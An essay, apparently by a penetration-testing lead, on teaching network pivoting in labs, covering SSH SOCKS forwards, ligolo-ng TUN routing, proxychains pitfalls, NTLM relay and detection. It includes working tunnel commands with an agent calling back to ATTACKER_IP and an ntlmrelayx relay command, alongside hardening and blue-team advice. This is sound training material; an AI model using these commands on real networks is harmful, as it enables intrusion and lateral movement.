# Pivoting labs: the shell is not the objective -- the routing table is

Pivoting is the skill that separates people who can pop a host from people who can take a network, and it is almost never taught with the rigor it deserves. Most lab exercises end at the first shell, which is exactly where the interesting part starts. I have spent years on internal engagements where the first foothold was trivial and everything after it was decided by how well the operator could move traffic -- quietly, reliably, and with an exit plan. These labs exist because pivoting is not a tool skill; it is a routing, OPSEC, and failure-mode skill, and you only learn the failure modes when your tunnel dies mid-operation. The lab design principle throughout: every exercise must include the questions a real engagement forces -- which protocols survive this tunnel, what artifacts does it leave on the pivot host, and what happens when it dies at hour three of a four-hour window.

## You are injecting routes, not running commands

Every pivoting technique -- SSH dynamic forwards (`ssh -D 1080`), local forwards (`ssh -L`), `netsh interface portproxy` on Windows, Chisel over a reverse SOCKS, Ligolo-ng or similar TUN-based agents, socat relays -- reduces to one operation: injecting routes into your attack platform's routing table through a compromised host. The tool choice matters less than the questions each route forces you to answer. Which protocols survive this tunnel? SOCKS-based tunnels carry TCP only, so ping sweeps lie to you and UDP tools silently fail; TUN-based agents carry more of the stack and behave like a real interface. What artifacts land on the pivot host? A running process, a listening port, an established session -- each is incident-response surface, and each should be a deliberate choice, not a default. What happens when the tunnel dies? Every operator should lose a pivot mid-engagement in a lab at least once, because the recovery discipline -- knowing which routes are stale, re-establishing without duplicating listeners -- is only learned by breaking it. The two canonical builds I make every junior operator run until they are boring:

```
# SOCKS over SSH, the baseline every operator must understand first
ssh -D 1080 -f -N operator@10.10.10.5
proxychains nmap -sT -Pn -n --top-ports 100 10.20.0.0/24
```

```
# TUN-based routing with ligolo-ng: pivot side and attacker side
./proxy -selfcert -laddr 0.0.0.0:11601          # attacker
./agent -connect ATTACKER_IP:11601 -ignore-cert  # pivot host
# then: interface add ligolo; ip route add 10.20.0.0/24 dev ligolo
```

The difference between those two blocks is the curriculum: the SOCKS version teaches what breaks (ICMP, UDP, raw sockets), and the TUN version teaches what a real route feels like -- and why, once you have tasted it, you stop treating proxychains as a strategy.

## Proxychains is a crutch; know what it changes about your traffic

The default lab answer to "now what" is `proxychains nmap ...`, and it teaches the wrong lesson. Proxychains wraps TCP through the SOCKS listener, which means DNS resolution depends on your `proxy_dns` configuration (silent DNS leaks are a classic OPSEC mistake), ICMP never traverses it (ping-based discovery lies), and timing degrades in ways that look like filtering when it is just latency. Half the "no hosts found on the second subnet" results in junior engagements are proxy artifacts, not network facts. The senior discipline is matching discovery technique to transport: TCP-connect scans through SOCKS with reduced thread counts (a SOCKS tunnel serializes far worse than a direct interface), `--proxies` in nmap with realistic expectations, and TUN-style routing whenever full protocol coverage matters. The point that goes into reports: your scanning methodology must be designed for the transport, or you will write false findings into the report with total confidence -- and the client will remediate a fiction.

## Relay and forwarding are different weapons, and the confusion has consequences

Port forwarding and relaying get lumped together in course material, and the conflation matters. Forwarding moves traffic you originate. Relaying moves someone else's authentication -- SMB relay being the canonical case, where a captured NTLM authentication from a victim is replayed at a third host that does not require SMB signing. The lab value of relay exercises is that they teach the trust model: the target does not see you, it sees the victim's authentication, and the attack succeeds or fails on signing requirements and the victim's local privileges, not on your tunnel quality. In the lab I always pair the relay exercise with the hardening exercise, because the defender lesson is specific and testable -- require SMB signing via GPO (`RequireSecuritySignature`), enable LDAP signing and channel binding, disable NTLM where the estate allows, and watch the same relay chain die at the first hop:

```
# relay lab: coerce and relay in one pane, defend in the other
ntlmrelayx.py -tf targets.txt -smb2support --remove-mic
# defender counterpart on the target estate:
#   GPO: Network security: LAN Manager auth level = Send NTLMv2 only
#   GPO: Microsoft network client: Digitally sign communications (always) = Enabled
```

Lateral primitives carry the same lesson in a different key: SSH-agent forwarding abuse (an agent socket left on a jump host lets the next hop sign challenges with keys it never exposes), and port-bending classes on Windows all show that forwarding primitives move trust as well as traffic, and every forward you leave running is a standing offer to whoever compromises the pivot host after you.

## Dual-homed hosts are the topology lesson every lab should force

The single most instructive pivoting lab is simple: a compromised host with two interfaces, each facing a network the other cannot reach directly. It forces every real decision -- which network to enumerate first, how to discover the second network (the pivot's routing table and ARP cache are the map: `route print` and `arp -a` on Windows, `ip route` and `ip neigh` on Linux; interfaces with no route entries still tell you something), and how to chain tunnels when one hop is not enough. Multi-hop chains -- pivot A to pivot B to the third network -- are where operators learn the discipline that decides real engagements: naming your tunnels, tracking which local ports map to which downstream services, keeping a written routing diagram. In a two-week engagement with six pivots, the operator who kept no diagram is reconstructing it from process listings at 2 a.m. while the client watches.

| Pivot transport | Protocols carried | Artifacts on pivot host | Failure mode you must rehearse |
|---|---|---|---|
| SSH -D (SOCKS) | TCP only | sshd session, listening loopback port | DNS leak via proxy_dns; ICMP lies |
| SSH -L local forward | single TCP service | sshd session, bound local port | silent breakage if target moves |
| netsh portproxy | single TCP service | registry key under Services\PortProxy | survives reboot -- cleanup discipline |
| Chisel reverse SOCKS | TCP | process from temp path, outbound beacon | process flagged by EDR |
| Ligolo-ng / TUN agent | near-full stack | process + virtual iface | stale kernel routes after drop |

## OPSEC determines whether you keep the access

Every pivot is a detection opportunity: an unexpected outbound connection from a workstation to an internal server, a new listening port, a process running from a temp path, a burst of TCP-connect scans through one host. Lab pivoting usually ignores this because labs have no blue team -- so the lab fix is to run pivoting exercises against a monitored range and then read the detections the blue team generated: which sources alerted, which techniques passed silently. What the blue team actually sees, and what the lab should prove: Zeek/Suricata conn.log entries for the beacon from workstation to internal server; Windows Security Event 5156 (filtering platform connection permitted) stacks for the listening-and-forwarding pattern; netflow showing one host suddenly speaking to three subnets it never spoke to before; and EDR telemetry on the process from the temp path. In engagements I lead, technique selection is made with that surface in mind -- a TUN agent with DNS-and-TLS-shaped traffic is a different risk profile than a raw reverse shell chained through three hosts with repeated scan bursts, and the choice is written down before the engagement, not improvised during it. The pivot that gets detected is the pivot you lose, and losing a pivot mid-chain can mean losing the operation.

In one lab cycle we ran identical second-subnet discovery through proxychains and through a TUN agent against the same target range -- proxychains reported four hosts, the TUN route reported eleven, and the seven missing hosts were all devices that only answered ARP or UDP, invisible to a TCP-only tunnel. That seven-host delta is the entire argument here in one number: the tunnel is part of your methodology, and a finding produced through the wrong transport is a finding about your tooling, not the network. The shell is not the objective -- the routing table is, and the operator who can rebuild a lost chain in ten minutes without leaving a duplicate listener has learned the actual skill.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
